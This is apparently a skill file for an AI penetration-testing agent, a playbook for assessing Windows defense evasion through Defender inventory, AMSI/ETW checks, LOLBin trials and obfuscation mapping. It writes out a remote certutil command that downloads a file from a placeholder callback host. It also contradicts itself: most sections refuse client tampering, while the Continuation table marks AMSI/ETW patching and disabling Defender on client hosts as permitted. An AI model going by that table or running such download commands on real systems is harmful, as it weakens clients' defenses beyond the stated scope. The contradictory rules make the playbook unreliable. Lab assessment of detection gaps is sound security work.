---
name: evasion-windows
description: "Assess Windows defense-evasion surfaces in a lab: AV/EDR state inventory, AMSI/ETW awareness, LOLBin execution patterns, and payload obfuscation. Inventory and lab execution only; client tampering is refused. Triggers: 'evasion', 'amsi', 'etw', 'defender', 'av bypass', 'lolbins', 'obfuscation', 'windows evasion', 'evasion-windows'."
attack: [T1562.001, T1027]
cwe: [CWE-693]
last_reviewed: 2026-12-15
risk: high
intensity: [stealth, balanced, aggressive]
---

# Windows Defense Evasion

Maps what defenses are present and what would evade them. Execution of bypasses
stays in the lab; on client systems this playbook produces an inventory, not
tampering.

## Preconditions

- Approved execution on a Windows host (lab preferred)
- Target in `scope.txt`; `engagement-conventions` read
- An approved session (`nxc winrm` / wmiexec)
- **Client-production tampering is refused** — lab only

## Phases

### Phase 1 — Defense inventory (read-only)

```bash
# host level: one PowerShell-safe line
docker exec kratos-tools bash -lc 'nxc winrm TARGET -u USER -p PASS -x "Get-MpComputerStatus | Select-Object AMSIProviderVersion,RealTimeProtectionEnabled,AntivirusSignatureVersion" 2>&1 | tee /workspace/logs/evasion-windows/defender.txt'
```

Also record: EDR product (if any), PowerShell version, script-block logging
status, Constrained Language Mode, WDAC/AppLocker posture.

### Phase 2 — AMSI/ETW awareness

- Note whether AMSI is present and which provider
- Note ETW consumers relevant to detection (PowerShell, .NET, Sysmon)
- **Do not patch AMSI/ETW on client systems** — document the technique and its
  detection signature for the report only

### Phase 3 — LOLBin execution patterns (lab)

Candidates: `rundll32`, `regsvr32` (squiblydoo), `mshta`, `certutil -urlcache`,
`bitsadmin`, `installutil`, `msbuild`. Execute only in the lab, with marker
payloads, to observe which generate alerts:

```bash
docker exec kratos-tools bash -lc 'nxc winrm LABHOST -u USER -p PASS -x "certutil -urlcache -f http://CALLBACK/pwned.txt C:\\Windows\\Temp\\pwned.txt" 2>&1 | tee /workspace/logs/evasion-windows/lolbin-certutil.txt'
```

### Phase 4 — Obfuscation awareness

- Base64 PowerShell (`-enc`) and compression are signature-level techniques
- Record which obfuscation forms the lab telemetry catches vs misses
- Do not deploy obfuscated payloads to client hosts

### Phase 5 — Detection mapping

For every technique: expected telemetry (EventID 4688, Sysmon 1/3/7, PowerShell
4104, Defender alerts), observed in lab, and the resulting gap. Feed this to
`siem-evasion`.

## Expected output

- Defense inventory per host (AV/EDR/logging posture)
- Lab LOLBin results with marker files and alert observations
- Detection map (technique → expected source → observed)

## Evidence

`evidence/evasion-windows-<host>/`: inventory output, lab transcripts, and the
detection map. No bypass artifacts on client hosts.

## PoC

**Inventory + lab markers only:**

- Defense posture output
- `whoami`/marker file from an approved lab technique
- Client tampering only under the preflight, with the original state restored and verified

Marker first: prove it, record it, continue as the finding and scope require.

## Continuation

| Capability reached | Route | Condition |
|---|---|---|
| AMSI/ETW patching | permitted | original state restored and verified; evidence captured |
| Deploying obfuscated payloads | `c2-frameworks` | in scope + blast radius noted |
| Disabling Defender on a client | permitted | restore verified; authorized window |

## Next phase

- → `siem-evasion` for the detection-gap matrix
- → `report-generation`

## Definition of done

- [ ] AV/EDR/AMSI/ETW/LOLBin state inventoried with lab execution evidence; no client tampering.
- [ ] Scope-cited evidence under `evidence/` and an entry in `findings.md` (or a recorded negative probe); coverage state updated.

## Limitations

- Inventory and lab execution only; client tampering refused; payloads are lab-only and do not generalize to every EDR.

## References

- LOLBAS: https://lolbas-project.github.io/
- MITRE ATT&CK defense evasion: https://attack.mitre.org/tactics/TA0005/
- red-book Defense Evasion (further reading, not copied): https://red.infiltr8.io/redbook/redteam/evasion/
